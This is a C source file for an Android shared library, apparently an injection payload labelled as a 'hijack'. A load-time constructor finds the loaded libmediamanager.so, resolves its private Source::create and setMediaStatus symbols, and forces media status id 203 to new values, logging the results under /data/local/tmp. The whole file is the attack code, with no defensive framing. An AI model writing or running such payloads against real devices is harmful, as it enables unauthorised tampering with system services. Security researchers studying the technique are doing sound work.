#include <stdio.h>
#include <stdarg.h>
#include <stdint.h>
#include <unistd.h>
#include <dlfcn.h>
#define LOGF "/data/local/tmp/smm_hijack_result.txt"
static void jam(const char* fmt,...){FILE* f=fopen(LOGF,"a");if(!f)return;va_list ap;va_start(ap,fmt);vfprintf(f,fmt,ap);va_end(ap);fputc('\n',f);fclose(f);}
typedef void (*CreateFn)(void* out,const void* listener);
typedef int (*SetStsFn)(void* self,int id,int sts);
__attribute__((constructor)) void init(void){
    jam("=== l4_125 loaded pid=%d",getpid());
    void* M=dlopen("libmediamanager.so",RTLD_NOW|RTLD_NOLOAD);
    if(!M){ jam("no libmediamanager"); return; }
    CreateFn create=(CreateFn)dlsym(M,"_ZN7android6Source6createERKNS_2spINS_15ISourceListenerEEE");
    SetStsFn setsts=(SetStsFn)dlsym(M,"_ZN7android6Source14setMediaStatusEii");
    if(!create||!setsts){ jam("missing"); return; }
    uint32_t sp=0,nul=0; create(&sp,&nul);
    if(!sp) return;
    jam("set 203->2 => %d", setsts((void*)(uintptr_t)sp,203,2));
    usleep(1200000);
    jam("set 203->3 => %d", setsts((void*)(uintptr_t)sp,203,3));
    jam("l4_125 done");
}
